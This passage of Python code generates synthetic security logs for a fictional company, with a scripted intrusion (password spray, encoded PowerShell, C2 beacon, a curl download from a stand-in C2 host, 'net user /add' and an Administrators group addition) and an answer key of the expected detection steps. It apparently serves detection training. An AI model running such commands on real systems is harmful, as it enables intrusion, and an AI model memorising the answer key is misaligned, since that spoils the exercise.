                         "OldUacValue": "0x0", "NewUacValue": "0x15", "UserAccountControl": "\r\n\t\t" + uac, "UserParameters": "%%1793",
                         "SidHistory": "-", "LogonHours": "%%1797", **over})
            title, head = "New Account", "A user account was created."
            g = lambda k: text(base[k])  # noqa: E731
            tail = f"""
Attributes:
	SAM Account Name:	{who}
	Display Name:		{p['full']}
	User Principal Name:	{p['upn']}
	Home Directory:		{g('HomeDirectory')}
	Home Drive:		{g('HomePath')}
	Script Path:		{g('ScriptPath')}
	Profile Path:		{g('ProfilePath')}
	User Workstations:	{g('UserWorkstations')}
	Password Last Set:	{g('PasswordLastSet')}
	Account Expires:		{g('AccountExpires')}
	Primary Group ID:	513
	Allowed To Delegate To:	-
	Old UAC Value:		0x0
	New UAC Value:		0x15
	User Account Control:	
		Account Disabled
		'Password Not Required' - Enabled
		'Normal Account' - Enabled
	User Parameters:	{g('UserParameters')}
	SID History:		{g('SidHistory')}
	Logon Hours:		{g('LogonHours')}

Additional Information:
	Privileges		-"""
        elif eid == 4740:
            base["TargetDomainName"] = p["host"]  # for 4740 this field is the caller computer
            title, head = "Account That Was Locked Out", "A user account was locked out."
            tail = f"\nAdditional Information:\n\tCaller Computer Name:\t{p['host']}"
        else:
            head = {4722: "A user account was enabled.", 4725: "A user account was disabled.", 4726: "A user account was deleted."}[eid]
            if eid == 4726:
                base["PrivilegeList"] = "-"
                tail = "\nAdditional Information:\n\tPrivileges\t-"
        dom = "" if eid == 4740 else f"\tAccount Domain:\t\t{p['domain']}\n"
        msg = f"{head}\n\n{self.subject_text(base)}\n{title}:\n\tSecurity ID:\t\t{p['sid']}\n\tAccount Name:\t\t{who}\n{dom}{tail}"
        self.windows("account_change", t, host, eid, ver, task, base, msg)

    def member_added(self, t, host, group, sid, member_dn, by="adm.jwalker"):
        """4732. On a member server MemberName is always "-"; on a domain controller it is the DN."""
        self.host = host
        gsid, gdom, _ = GROUPS[group]
        d = {"MemberName": member_dn, "MemberSid": sid, "TargetUserName": group, "TargetDomainName": gdom, "TargetSid": gsid, **self.subject(by), "PrivilegeList": "-"}
        self.windows("account_change", t, host, 4732, 0, "Security Group Management", d, f"""A member was added to a security-enabled local group.

{self.subject_text(d)}
Member:
	Security ID:		{sid}
	Account Name:		{member_dn}

Group:
	Security ID:		{gsid}
	Group Name:		{group}
	Group Domain:		{gdom}

Additional Information:
	Privileges:		-""")

    def special_logon(self, t, host, who):  # 4672, no route
        self.host = host
        privs = ["SeSecurityPrivilege", "SeBackupPrivilege", "SeRestorePrivilege", "SeDebugPrivilege", "SeImpersonatePrivilege"]
        d = {**self.subject(who), "PrivilegeList": "\r\n\t\t\t".join(privs)}
        self.windows("unmapped_events", t, host, 4672, 0, "Special Logon", d,
                     f"Special privileges assigned to new logon.\n\n{self.subject_text(d)}\nPrivileges:\t\t" + "\n\t\t\t".join(privs))

    def log_cleared(self, t, host, who):  # 1102, UserData, no route
        self.host = host
        d = self.subject(who)
        self.windows("unmapped_events", t, host, 1102, 0, "Log clear", {}, "The audit log was cleared.\n" + self.subject_text(d).rstrip().replace("Account ", ""),
                     user_data={"name": "LogFileCleared", "data": d}, provider=("Microsoft-Windows-Eventlog", "{fc65ddd8-d6ef-4962-83d5-6e5cfe9ce148}"),
                     pub="Microsoft-Windows-Eventlog")

    # ---- Sysmon
    def sysmon_event(self, table, t, host, eid, version, task, data):
        title = {1: "Process Create", 3: "Network connection detected", 11: "File created", 22: "Dns query"}[eid]
        message = f"{title}:\r\n" + "\r\n".join(f"{k}: {v}" for k, v in data.items())
        task = f"{title} (rule: {task})"
        self.sysmon.append((t, {
            "event_id": {"qualifiers": 0, "id": eid}, "provider": {"name": SYSMON[0], "guid": SYSMON[1], "event_source": ""},
            "system_time": t.strftime("%Y-%m-%dT%H:%M:%S.%f") + f"{self.r.randrange(10)}Z", "computer": f"{host}.{FQDN}",
            "channel": "Microsoft-Windows-Sysmon/Operational", "record_id": 0, "level": "Information", "message": message, "task": task,
            "opcode": "Info", "keywords": ["0x8000000000000000"], "event_data": data, "version": version,
            "security": {"user_id": "S-1-5-18", "user_name": "NT AUTHORITY\\SYSTEM", "domain": "NT AUTHORITY", "account": "SYSTEM", "account_type": "WellKnownGroup"},
            "execution": {"process_id": 3412, "thread_id": self.r.randrange(200, 9000, 4)}, "correlation": {},
            "rendering_info": {"culture": "en-US", "message": message, "level": "Information", "task": task, "opcode": "Info",
                               "channel": "Microsoft-Windows-Sysmon/Operational", "provider": SYSMON[0], "keywords": []}}))
        self.count(table, "windows_sysmon")

    @staticmethod
    def utc(t):
        return t.strftime("%Y-%m-%d %H:%M:%S.") + f"{t.microsecond // 1000:03d}"

    def sysmon_process(self, t, host, who, image, cmd, parent="cmd", parent_cmd=None, cwd=None, integrity="Medium", rule="-", version=None):
        img, par = IMAGES[image], IMAGES[parent]
        sha1, md5, sha256 = self.hashes[image]
        user = f"{self.people[who]['domain']}\\{who}" if who in self.people else who
        path = img[0].format(user=who)
        self.sysmon_event("process_activity", t, host, 1, 5, "ProcessCreate", {
            "RuleName": rule, "UtcTime": self.utc(t), "ProcessGuid": self.sysmon_guid(host), "ProcessId": str(self.r.randrange(1000, 30000, 4)), "Image": path,
            "FileVersion": version or img[5], "Description": img[2], "Product": img[3], "Company": img[4], "OriginalFileName": img[1], "CommandLine": cmd,
            "CurrentDirectory": cwd or f"C:\\Users\\{who}\\", "User": user, "LogonGuid": self.sysmon_guid(host), "LogonId": self.hexid(), "TerminalSessionId": "1",
            "IntegrityLevel": integrity,
            "Hashes": f"SHA1={sha1.upper()},MD5={md5.upper()},SHA256={sha256.upper()},IMPHASH={hashlib.md5(image.encode()).hexdigest().upper()}",
            "ParentProcessGuid": self.sysmon_guid(host), "ParentProcessId": str(self.r.randrange(1000, 30000, 4)), "ParentImage": par[0].format(user=who),
            "ParentCommandLine": parent_cmd or f'"{par[0].format(user=who)}"', "ParentUser": user})

    def sysmon_net(self, t, host, src, who, image, dst, dport, dhost="-", proto="tcp", initiated=True, portname="https"):
        six = "true" if ":" in dst else "false"
        self.sysmon_event("network_activity", t, host, 3, 5, "NetworkConnect", {
            "RuleName": "Usermode", "UtcTime": self.utc(t), "ProcessGuid": self.sysmon_guid(host), "ProcessId": str(self.r.randrange(1000, 30000, 4)),
            "Image": IMAGES[image][0].format(user=who), "User": f"CORP\\{who}" if who in self.people else who, "Protocol": proto,
            "Initiated": "true" if initiated else "false", "SourceIsIpv6": six, "SourceIp": src, "SourceHostname": f"{host}.{FQDN}",
            "SourcePort": str(self.r.randint(49152, 65535)) if initiated else "5353", "SourcePortName": "-" if initiated else "mdns",
            "DestinationIsIpv6": six, "DestinationIp": dst, "DestinationHostname": dhost, "DestinationPort": str(dport), "DestinationPortName": portname})

    def sysmon_file(self, t, host, who):  # 11, no route
        self.sysmon_event("unmapped_events", t, host, 11, 2, "FileCreate", {
            "RuleName": "Downloads", "UtcTime": self.utc(t), "ProcessGuid": self.sysmon_guid(host), "ProcessId": str(self.r.randrange(1000, 30000, 4)),
            "Image": IMAGES["outlook"][0], "TargetFilename": f"C:\\Users\\{who}\\Downloads\\invoice-{self.r.randint(100, 999)}.docm",
            "CreationUtcTime": self.utc(t), "User": f"CORP\\{who}"})

    # ---- osquery
    LINUX = {"app01": ("ubuntu", "Ubuntu", "22.04.5 LTS", "10.20.2.21"), "app09": ("ubuntu", "Ubuntu", "22.04.5 LTS", "10.20.2.29"), "web01": ("ubuntu", "Ubuntu", "22.04.5 LTS", "10.20.2.11"), "pgsql01": ("rhel", "Red Hat Enterprise Linux", "9.5", "10.20.2.12")}

    def osquery(self, table, t, host, name, columns, action="added", logged_in=None):
        mac = host.startswith("mac-")
        plat, osn, osv, ip = ("darwin", "macOS", "15.7.2", "10.20.5.31") if mac else ("windows", "Microsoft Windows 11 Enterprise", "10.0.22631", self.windows_clients[host]) if host in self.windows_clients else self.linux[host]
        log = t + dt.timedelta(seconds=self.r.randint(5, 55))
        uid, serial = str(uuid.uuid5(uuid.NAMESPACE_DNS, host)).upper(), "SN" + hashlib.md5(host.encode()).hexdigest()[:10].upper()
        self.device_ids |= {uid, serial}
        rec = {"name": name, "hostIdentifier": uid, "calendarTime": log.strftime("%a %b %d %H:%M:%S %Y UTC"), "unixTime": int(log.timestamp()),
               "epoch": 0, "counter": self.r.randint(100, 9000), "numerics": False,
               "decorations": {"host_uuid": uid, "hostname": f"{host}.{FQDN}", "username": logged_in or "root", "platform": plat, "os_name": osn,
                               "os_version": osv, "hardware_serial": serial, "primary_ip": ip}}
        if isinstance(columns, list):
            rec.update({"snapshot": columns, "action": "snapshot"})
        else:
            rec.update({"columns": columns, "action": action})
        self.osq.append((t, rec))
        self.count(table, "osquery")

    def osq_process(self, t, host, who, path, cmdline, cwd=None, parent=("/usr/bin/bash", "-bash"), image="bash", env="", root=False, own_file=False):
        uid = "0" if who == "root" else str(self.people[who]["uid"])
        run = "0" if root else uid
        ts = str(int(t.timestamp()))
        sha1, md5, sha256 = self.hashes[image]
        self.osquery("process_activity", t, host, "pack_endpoint_process_events", {
            "pid": str(self.r.randint(2000, 90000)), "path": path, "mode": "0100755", "cmdline": cmdline, "cmdline_size": str(len(cmdline)),
            "env": env, "env_count": str(env.count("=")), "env_size": str(len(env)), "cwd": cwd or f"/home/{who}", "auid": uid, "uid": run, "euid": run,
            "suid": run, "fsuid": run, "gid": run, "egid": run, "sgid": run, "fsgid": run, "owner_uid": uid if own_file else "0", "owner_gid": uid if own_file else "0", "atime": ts,
            "mtime": "1764547200", "ctime": "1764633600", "btime": "1764547200", "overflows": "", "parent": str(self.r.randint(1000, 1999)),
            "time": ts, "uptime": str(self.r.randint(10000, 900000)), "eid": f"{self.r.randrange(10**10):010d}", "status": "0", "syscall": "execve",
            # joined in the scheduled query: users, groups, hash, processes AS parent
            "username": who, "effective_username": "root" if run == "0" else who, "groupname": "root" if run == "0" else "domain users",
            "sha1": sha1, "md5": md5, "sha256": sha256, "parent_path": parent[0], "parent_cmdline": parent[1]}, logged_in=who)

    def osq_mac(self, t, host, who, path, cmdline, event="exec", image="zoom", exit_code="", team="BJ4HAAB9B3", signing="us.zoom.xos"):
        uid = str(self.people[who]["uid"]) if who in self.people else "0"
        self.osquery("process_activity", t, host, "pack_endpoint_es_process_events", {
            "version": "8", "seq_num": str(self.r.randint(1, 10**6)), "global_seq_num": str(self.r.randint(1, 10**6)), "pid": str(self.r.randint(500, 60000)),
            "path": path, "parent": "1", "original_parent": "1", "cmdline": cmdline, "cmdline_count": str(cmdline.count(" ") + 1), "env": "",
            "env_count": "0", "cwd": f"/Users/{who}", "uid": uid, "euid": uid, "gid": "20", "egid": "20", "username": who, "signing_id": signing,
            "team_id": team, "cdhash": self.hashes[image][0], "platform_binary": "0", "exit_code": exit_code, "child_pid": "",
            "time": str(int(t.timestamp())), "event_type": event, "codesigning_flags": "VALID, RUNTIME", "eid": f"{self.r.randrange(10**10):010d}"}, logged_in=who)

    def osq_socket(self, t, host, who, action, path, remote, rport, local=None, lport=None, proto="6", image="ssh", status="succeeded"):
        uid = "0" if who == "root" else str(self.people[who]["uid"])
        self.osquery("network_activity", t, host, "pack_endpoint_socket_events", {
            "action": action, "pid": str(self.r.randint(2000, 90000)), "path": path, "fd": str(self.r.randint(3, 40)), "auid": uid, "status": status,
            "family": "10" if ":" in (remote or "") else "2", "protocol": proto, "local_address": local or self.linux[host][3], "remote_address": remote,
            "local_port": str(lport or self.r.randint(32768, 60999)), "remote_port": str(rport), "socket": "", "time": str(int(t.timestamp())),
            "uptime": str(self.r.randint(10000, 900000)), "eid": f"{self.r.randrange(10**10):010d}", "success": "1" if status == "succeeded" else "0",
            "username": who, "sha256": self.hashes[image][2]}, logged_in=who)

    def osq_open_socket(self, t, host, who):  # snapshot row logged as an event (--logger_snapshot_event_type)
        uid = str(self.people[who]["uid"])
        self.osquery("network_activity", t, host, "pack_endpoint_process_open_sockets", {
            "pid": str(self.r.randint(2000, 90000)), "fd": str(self.r.randint(3, 40)), "socket": str(self.r.randint(10**5, 10**6)), "family": "2",
            "protocol": "6", "local_address": self.linux[host][3], "remote_address": "10.20.2.12", "local_port": str(self.r.randint(32768, 60999)),
            "remote_port": "5432", "state": "ESTABLISHED", "net_namespace": "4026531840", "name": "psql", "path": "/usr/bin/psql",
            "cmdline": f"psql -h pgsql01 -U {who} claims", "uid": uid, "username": who, "sha256": self.hashes["psql"][2]}, action="snapshot", logged_in=who)

    # ---- syslog
    def log(self, table, t, host, app, pid, pri, msg, sd="-"):
        if host == "pgsql01":  # rsyslog, RSYSLOG_SyslogProtocol23Format
            line = f"<{pri}>1 {t.strftime('%Y-%m-%dT%H:%M:%S.%f')}+00:00 {host}.{FQDN} {app} {pid or '-'} - {sd} {msg}"
        else:  # RFC 3164
            line = f"<{pri}>{t.strftime('%b')} {t.day:2d} {t.strftime('%H:%M:%S')} {host} {app}{f'[{pid}]' if pid else ''}: {msg}"
        self.syslog.append((t, line))
        self.count(table, "syslog")

    SD = '[timeQuality tzKnown="1" isSynced="1" syncAccuracy="1250"][origin ip="10.20.2.12" swVersion="8.2102.0"]'

    def ssh(self, t, host, who, ip, method="publickey", ok=True, invalid=False, table="authentication"):
        pid, port = self.r.randint(1000, 60000), self.r.randint(32768, 60999)
        fp = "SHA256:" + base64.b64encode(hashlib.sha256(("key:" + who).encode()).digest()).decode().rstrip("=")
        self.device_ids.add(fp) if method == "publickey" else None
        key = f": ED25519 {fp}" if method == "publickey" else ""
        verb = "Accepted" if ok else "Failed"
        self.log(table, t, host, "sshd", pid, 86, f"{verb} {method} for {'invalid user ' if invalid else ''}{who} from {ip} port {port} ssh2{key if ok or key else ''}", self.SD)
        return pid

    def ssh_session(self, t, host, who, pid, opened):
        uid = self.people[who]["uid"]
        if opened:  # no route: "Accepted" already says it
            self.log("unmapped_events", t, host, "sshd", pid, 86, f"pam_unix(sshd:session): session opened for user {who}(uid={uid}) by (uid=0)", self.SD)
        else:
            self.log("authentication", t, host, "sshd", pid, 86, f"pam_unix(sshd:session): session closed for user {who}", self.SD)

    def sudo(self, t, host, who, cmd, target="root", error=None, tty="pts/0"):
        self.log("authentication", t, host, "sudo", self.r.randint(1000, 60000) if host == "pgsql01" else None, 85,
                 f"{who} : {error + ' ; ' if error else ''}TTY={tty} ; PWD=/home/{who} ; USER={target} ; COMMAND={cmd}", self.SD)

    # ---- Active Directory
    def directory(self):
        base = dt.datetime(2026, 12, 14, 2, 0, tzinfo=UTC)
        rows = [(p, base) for p in self.people.values() if p["logon"] not in {h[0] for h in NEW_HIRES} | {LOCAL_USER, INTRUDER[0]} and p["uid"] < 30000]
        for p, exported in rows:
            changed = dt.datetime(2026, 1 + p["uid"] % 9, 11, 14, 5, p["uid"] % 60, tzinfo=UTC)
            if p["logon"] == "maria.lopez":
                old = {**p, "logon": RENAMED_FROM[0], "full": RENAMED_FROM[1], "mail": f"{RENAMED_FROM[0]}@{MAIL}", "upn": f"{RENAMED_FROM[0]}@{FQDN}"}
                self.ad_user(old, changed, exported)
                changed, exported = RENAMED_AT, base + dt.timedelta(days=2)
            self.ad_user(p, changed, exported)
        for host, os_name in (("WS-0142", "Windows 11 Enterprise"), ("SRV-FILE01", "Windows Server 2022 Standard")):  # computers: no route
            self.ad.append((base, {
                "exportedAt": base.strftime("%Y-%m-%dT%H:%M:%SZ"), "exportServer": f"SRV-DC01.{FQDN}", "objectClass": ["top", "person", "organizationalPerson", "user", "computer"],
                "sAMAccountType": 805306369, "objectSid": f"{DOMAIN_SID}-{3000 + len(self.ad)}", "sAMAccountName": host + "$", "name": host, "dNSHostName": f"{host}.{FQDN}",
                "distinguishedName": f"CN={host},OU=Workstations,{BASE_DN}", "operatingSystem": os_name, "userAccountControl": 4096}))
            self.count("unmapped_events", "active_directory")

    def ad_user(self, p, changed, exported):
        z = lambda t: t.strftime("%Y-%m-%dT%H:%M:%SZ")  # noqa: E731
        svc = p["logon"].startswith("svc.")
        boss = self.people.get(p["manager"] or "")
        groups = [f"CN=GRP-{p['dept'].replace(' ', '')},OU=Groups,{BASE_DN}", f"CN=GRP-VPN-Users,OU=Groups,{BASE_DN}"]
        if p["logon"].startswith("adm."):
            groups.append(f"CN=Domain Admins,CN=Users,{BASE_DN}")
        given, _, sn = p["full"].partition(" ")
        rec = {
            "exportedAt": z(exported), "exportServer": f"SRV-DC01.{FQDN}", "objectClass": ["top", "person", "organizationalPerson", "user"], "sAMAccountType": 805306368,
            "objectGUID": str(uuid.uuid5(uuid.NAMESPACE_DNS, p["sid"])), "objectSid": p["sid"], "sAMAccountName": p["logon"], "userPrincipalName": p["upn"],
            "cn": p["full"], "name": p["full"], "displayName": p["full"], "givenName": given, "sn": sn, "mail": p["mail"],
            "proxyAddresses": [f"SMTP:{p['mail']}", f"smtp:{p['logon']}@mail.{MAIL}"], "department": p["dept"], "title": p["title"], "company": "Example Corp",
            "physicalDeliveryOfficeName": "Austin HQ" if p["uid"] % 2 else "Dublin", "employeeType": "Service" if svc else "Employee",
            "manager": self.dn(boss["full"], boss["logon"]) if boss else None, "userAccountControl": 66048 if svc else 514 if p["logon"] == "karen.silva" else 512,
            "adminCount": 1 if p["logon"].startswith("adm.") else 0, "whenCreated": z(dt.datetime(2019 + p["uid"] % 6, 3, 4, 9, 0, tzinfo=UTC)), "whenChanged": z(changed),
            "pwdLastSet": z(changed - dt.timedelta(days=3)), "lastLogonTimestamp": z(exported - dt.timedelta(days=p["uid"] % 9, hours=3)),
            "accountExpires": "2027-12-31T00:00:00Z" if svc else None, "badPwdCount": p["uid"] % 3, "logonCount": 100 + p["uid"] % 700, "primaryGroupID": 513,
            "homeDirectory": f"\\\\SRV-FILE01\\home$\\{p['logon']}", "homeDrive": "H:", "scriptPath": "logon.cmd",
            "memberOf": groups, "servicePrincipalName": ["MSSQLSvc/SRV-SQL01.corp.example.com:1433"] if svc else [],
            "sIDHistory": [f"{OLD_DOMAIN_SID}-{p['uid'] % 1000 + 5000}"] if p["logon"] in ("henry.osei", "carol.white") else [],
            "distinguishedName": self.dn(p["full"], p["logon"])}
        self.ad.append((exported, rec))
        self.count("user_directory", "active_directory")

    def ad_computer(self, host, sid, when):  # no route
        self.ad.append((when, {
            "exportedAt": when.strftime("%Y-%m-%dT%H:%M:%SZ"), "exportServer": f"SRV-DC01.{FQDN}", "objectClass": ["top", "person", "organizationalPerson", "user", "computer"],
            "sAMAccountType": 805306369, "objectSid": sid, "sAMAccountName": host + "$", "name": host, "dNSHostName": f"{host}.{FQDN}",
            "distinguishedName": f"CN={host},OU=Workstations,{BASE_DN}", "operatingSystem": "Windows 11 Enterprise", "userAccountControl": 4096}))
        self.count("unmapped_events", "active_directory")

    # ------------------------------------------------ content
    def incident(self):
        """Password spray -> one success -> encoded PowerShell -> beacon -> lateral logon -> new administrator."""
        keep, self.r = self.r, random.Random("incident")
        at = lambda h, m, s=0: dt.datetime(2026, 12, 16, h, m, s, self.r.randrange(10**6), tzinfo=UTC)  # noqa: E731
        who, new, client, addr = VICTIM[0], INTRUDER[0], VICTIM[7], VICTIM[8]
        t0 = at(2, 5)
        accounts = GUESSED + self.background[:8]
        for lap in range(2):  # two passwords, 41 accounts, one try each: below the lockout threshold
            for i, name in enumerate(accounts + [who]):
                self.logon_failed(t0 + dt.timedelta(minutes=20 * lap, seconds=25 * i), GATEWAY[0], name, SPRAY_IP, sub="0xc0000064" if name in GUESSED else "0xc000006a")
        for i, name in enumerate(accounts[:10]):
            self.ssh(at(2, 50, 5 * i), "web01", name, SPRAY_IP, "password", ok=False, invalid=True)
        self.logon(at(2, 52), GATEWAY[0], who, 3, SPRAY_IP, package="NTLM")
        self.logon(at(2, 54), client, who, 10, GATEWAY[1], client, package="Negotiate", version=3)
        cmd = "powershell.exe -NoProfile -WindowStyle Hidden -EncodedCommand " + base64.b64encode("Start-Sleep -Seconds 5; Write-Output 'demo incident'".encode("utf-16-le")).decode()
        self.created(at(2, 58), client, who, "powershell", cmd, "C:\\Windows\\explorer.exe")
        self.sysmon_process(at(2, 58, 1), client, who, "powershell", cmd)
        for m in (59, 59 + 10, 59 + 20):
            self.sysmon_net(at(2 + m // 60, m % 60), client, addr, who, "powershell", C2_IP, 443, C2_HOST)
        self.explicit(at(3, 22), client, who, who, TARGET[0])
        self.logon(at(3, 22, 2), TARGET[0], who, 3, addr, client)
        self.ssh(at(3, 26), "app09", who, addr, "password")
        self.osq_process(at(3, 27), "app09", who, "/usr/bin/curl", f"curl -s -o /tmp/.cache https://{C2_HOST}/u", image="curl-linux")
        self.osq_socket(at(3, 27, 1), "app09", who, "connect", "/usr/bin/curl", C2_IP, 443, image="curl-linux")
        self.created(at(3, 34), TARGET[0], who, "net", f"net user {new} {self.secret(12)} /add /domain", SYS32 + "cmd.exe", elevation="%%1937", label="S-1-16-12288")
        self.account(at(3, 35), 4720, new, by=who)
        self.account(at(3, 35, 30), 4722, new, by=who)
        self.member_added(at(3, 41), TARGET[0], "Administrators", self.people[new]["sid"], "-", by=who)
        self.logon(at(3, 48), TARGET[0], new, 3, addr, client)
        self.ad_user(self.people[new], at(3, 35, 30).replace(microsecond=0), END + dt.timedelta(hours=2))
        self.ad[-1][1].update(whenCreated="2026-12-16T03:35:00Z", pwdLastSet="2026-12-16T03:35:00Z", lastLogonTimestamp="2026-12-16T03:48:00Z", badPwdCount=0, logonCount=1)
        self.r = keep

    def incident_facts(self):
        host = lambda h: {"class": "hostname", "value": f"{h}.{FQDN}"}  # noqa: E731
        ip, user = (lambda v: {"class": "ip", "value": v}), (lambda v: {"class": "username", "value": v})
        who, new, client = VICTIM[0], INTRUDER[0], VICTIM[7]
        win, sysm, a, p, n, c = "windows_security", "windows_sysmon", "authentication", "process_activity", "network_activity", "account_change"

        def step(name, start, end, table, source, count, equals=None, **idx):
            return {"step": name, "from": f"2026-12-16T{start}:00Z", "to": f"2026-12-16T{end}:00Z", "table": table, "source": source, "count": count,
                    "idx": {k + "_idx": v for k, v in idx.items()}, "equals": equals or {}}
        return {
            "username": who, "person_name": VICTIM[1], "sid": self.people[who]["sid"], "new_username": new, "new_sid": self.people[new]["sid"],
            "workstation": f"{client}.{FQDN}", "workstation_ip": VICTIM[8], "gateway": f"{GATEWAY[0]}.{FQDN}", "gateway_ip": GATEWAY[1], "server": f"{TARGET[0]}.{FQDN}",
            "linux_server": f"app09.{FQDN}", "spray_ip": SPRAY_IP, "beacon_ip": C2_IP, "beacon_hostname": C2_HOST, "sprayed_accounts": len(GUESSED) + 9,
            "from": "2026-12-16T02:05:00Z", "to": "2026-12-16T03:49:00Z",
            "note": "Filter: every <column>_idx in idx equals the index of its value, every column in equals has that value, source equals source. Times: from <= event_time < to.",
            "steps": [
                step("password spray on the gateway", "02:05", "02:50", a, win, 82, {"status_id": 2}, src_endpoint_ip=ip(SPRAY_IP), device_hostname=host(GATEWAY[0])),
                step("password spray by ssh", "02:50", "02:52", a, "syslog", 10, {"status_id": 2}, src_endpoint_ip=ip(SPRAY_IP)),
                step("first success", "02:52", "02:53", a, win, 1, {"status_id": 1}, src_endpoint_ip=ip(SPRAY_IP), user_name=user(who)),
                step("remote desktop to the workstation", "02:54", "02:55", a, win, 1, {"logon_type_id": 10}, device_hostname=host(client), src_endpoint_ip=ip(GATEWAY[1]), user_name=user(who)),
                step("encoded PowerShell (Security)", "02:58", "02:59", p, win, 1, {"process_name": "powershell.exe"}, device_hostname=host(client), user_name=user(who)),
                step("encoded PowerShell (Sysmon)", "02:58", "02:59", p, sysm, 1, {"process_name": "powershell.exe"}, device_hostname=host(client), user_name=user(who)),
                step("beacon from the workstation", "02:59", "03:20", n, sysm, 3, {"dst_endpoint_port": 443}, device_hostname=host(client), dst_endpoint_ip=ip(C2_IP), dst_endpoint_hostname={"class": "hostname", "value": C2_HOST}),
                step("explicit credentials", "03:22", "03:23", a, win, 1, {"metadata_event_code": "4648"}, device_hostname=host(client), dst_endpoint_hostname=host(TARGET[0])),
                step("lateral logon to the server", "03:22", "03:23", a, win, 1, {"logon_type_id": 3}, device_hostname=host(TARGET[0]), src_endpoint_ip=ip(VICTIM[8]), src_endpoint_hostname=host(client), user_name=user(who)),
                step("lateral logon to Linux", "03:26", "03:27", a, "syslog", 1, {"status_id": 1}, device_hostname=host("app09"), src_endpoint_ip=ip(VICTIM[8]), user_name=user(who)),
                step("download on Linux", "03:27", "03:28", p, "osquery", 1, {"process_name": "curl"}, device_hostname=host("app09"), user_name=user(who)),
                step("connection from Linux", "03:27", "03:28", n, "osquery", 1, None, device_hostname=host("app09"), dst_endpoint_ip=ip(C2_IP)),
                step("net user /add", "03:34", "03:35", p, win, 1, {"process_name": "net.exe"}, device_hostname=host(TARGET[0]), user_name=user(who)),
                step("account created", "03:35", "03:36", c, win, 1, {"activity_name": "Create"}, actor_user_name=user(who), user_name=user(new)),
                step("account enabled", "03:35", "03:36", c, win, 1, {"activity_name": "Enable"}, actor_user_name=user(who), user_name=user(new)),
                step("added to Administrators", "03:41", "03:42", c, win, 1, {"group_name": "Administrators"}, actor_user_name=user(who), user_name=user(new), device_hostname=host(TARGET[0])),
                step("logon of the new account", "03:48", "03:49", a, win, 1, {"status_id": 1}, user_name=user(new), device_hostname=host(TARGET[0]), src_endpoint_ip=ip(VICTIM[8]))],
            "rows_by_user_name_idx": {a: {win: 6, "syslog": 1}, p: {win: 2, sysm: 1, "osquery": 1}, n: {sysm: 3, "osquery": 1}, "user_directory": {"active_directory": 1}},
            "rows_by_actor_user_name_idx": {a: {win: 1}, c: {win: 3}},
            "rows_by_new_user_name_idx": {a: {win: 1}, c: {win: 3}, "user_directory": {"active_directory": 1}},
            "rows_by_new_user_sid_idx": {a: {win: 1}, c: {win: 3}, "user_directory": {"active_directory": 1}},
        }

    # ---- population and background of --people / --days
    def populate(self, people):
        """More people, each with a workstation. All are in the directory export and in a host inventory (osquery, no route)."""
        r = random.Random(f"population:{people}")
        taken = {p["full"] for p in self.people.values()}
        names = [f"{a} {b}" for a in FIRST for b in LAST if f"{a} {b}" not in taken]
        r.shuffle(names)
        self.servers = list(SERVERS)[:2] + [f"SRV-{k}{i:02d}" for i in range(1, 7) for k in ("FILE", "APP", "PRINT", "WEB", "SQL") if (k, i) not in (("FILE", 1), ("SQL", 1), ("APP", 1))]
        self.linux.update({f"{k}{i:02d}": ("ubuntu", "Ubuntu", "22.04.5 LTS", f"10.20.3.{j * 20 + i}") for j, (k, n) in enumerate((("web", 9), ("app", 9), ("pgsql", 5))) for i in range(2, n) if (k, i) != ("app", 9)})
        self.linux_pick = ["web01", "pgsql01"] + [h for h in self.linux if h not in self.LINUX]
        self.humans, self.services = list(self.background), ["svc.sqlbackup", "svc.deploy"]
        for i in range(people):
            service = i % 50 == 49
            n = i // 50
            name = f"{SERVICES[n % len(SERVICES)].title()} Service {n // len(SERVICES) + 1:02d}" if service else names[i]
            logon = f"svc.{SERVICES[n % len(SERVICES)]}{n // len(SERVICES) + 1:02d}" if service else name.lower().replace(" ", ".")
            dept, titles = JOBS[5] if service else JOBS[min(int(r.expovariate(0.45)), len(JOBS) - 1)]
            host, ip = f"WS-{1000 + i}", f"10.20.{16 + i // 250}.{1 + i % 250}"
            boss = "carol.white" if service else r.choice(self.humans[-40:]) if i > 40 else "henry.osei"
            self.add_person(logon, name, 10000 + i, 30000 + i, dept, "Service account" if service else r.choice(titles), boss, host, ip)
            (self.services if service else self.humans).append(logon)
            self.windows_clients[host] = ip
        cum = lambda ws: list(itertools.accumulate(ws))  # noqa: E731
        self.weights = {"humans": cum(r.lognormvariate(0, 0.9) for _ in self.humans), "services": cum(1 / (i + 1) for i in range(len(self.services))),
                        "servers": cum(1 / (i + 1) ** 1.2 for i in range(len(self.servers))), "linux_pick": cum(1 / (i + 1) ** 0.8 for i in range(len(self.linux_pick)))}
        self.new_people = [p for p in self.people.values() if p["uid"] >= 30000]

    def export_population(self, people):
        base = dt.datetime(2026, 12, 14, 2, 0, tzinfo=UTC)
        for p in people:
            i = p["uid"] - 30000
            self.ad_user(p, dt.datetime(2026, 1 + i % 9, 1 + i % 28, 14, 5, i % 60, tzinfo=UTC), base)
            self.ad_computer(p["host"], f"{DOMAIN_SID}-{50000 + i}", base)
            self.osquery("unmapped_events", base + dt.timedelta(minutes=30, seconds=i % 1800), p["host"], "pack_endpoint_system_info", {
                "computer_name": p["host"], "hostname": f"{p['host']}.{FQDN}", "cpu_logical_cores": "8", "physical_memory": "34359738368", "hardware_vendor": "Example Hardware", "hardware_model": "Model 14"})

    def pick(self, kind):
        w = self.weights[kind]
        return getattr(self, kind)[bisect.bisect_left(w, self.r.random() * w[-1])]

    @staticmethod
    def load(t):
        """Relative activity of people at time t (UTC): office hours, evenings, nights, weekends."""
        h = 1.0 if 8 <= t.hour < 17 else 0.35 if t.hour in (7, 17, 18) else 0.12 if 19 <= t.hour < 23 else 0.03
        return h * (0.08 if t.weekday() >= 5 else 1)

    def demo_event(self, start, people_share):
        t = start + dt.timedelta(microseconds=self.r.randrange(int(SLICE.total_seconds()) * 1_000_000))
        if self.r.random() < people_share:
            return self.noise(t, self.pick("humans"))
        r, who = self.r, self.pick("services")
        p, x = self.people[who], r.random()
        if x < 0.5:
            self.logon(t, self.pick("servers"), who, 3, p["ip"])
        elif x < 0.7:
            self.logoff(t, self.pick("servers"), who)
        elif x < 0.8:
            self.sysmon_process(t, self.pick("servers"), who, "sqlbackup", f"sqlbackup.exe --out=D:\\backup\\{t:%Y%m%d} --quiet", parent="svchost")
        elif x < 0.9:
            self.osq_process(t, self.pick("linux_pick"), who, "/usr/bin/psql", "psql -h pgsql01 -c 'select 1' claims", image="psql")
        else:
            self.osq_socket(t, self.pick("linux_pick"), who, "connect", "/usr/bin/psql", "10.20.2.12", 5432, image="psql")

    def stream(self, out, rows, days):
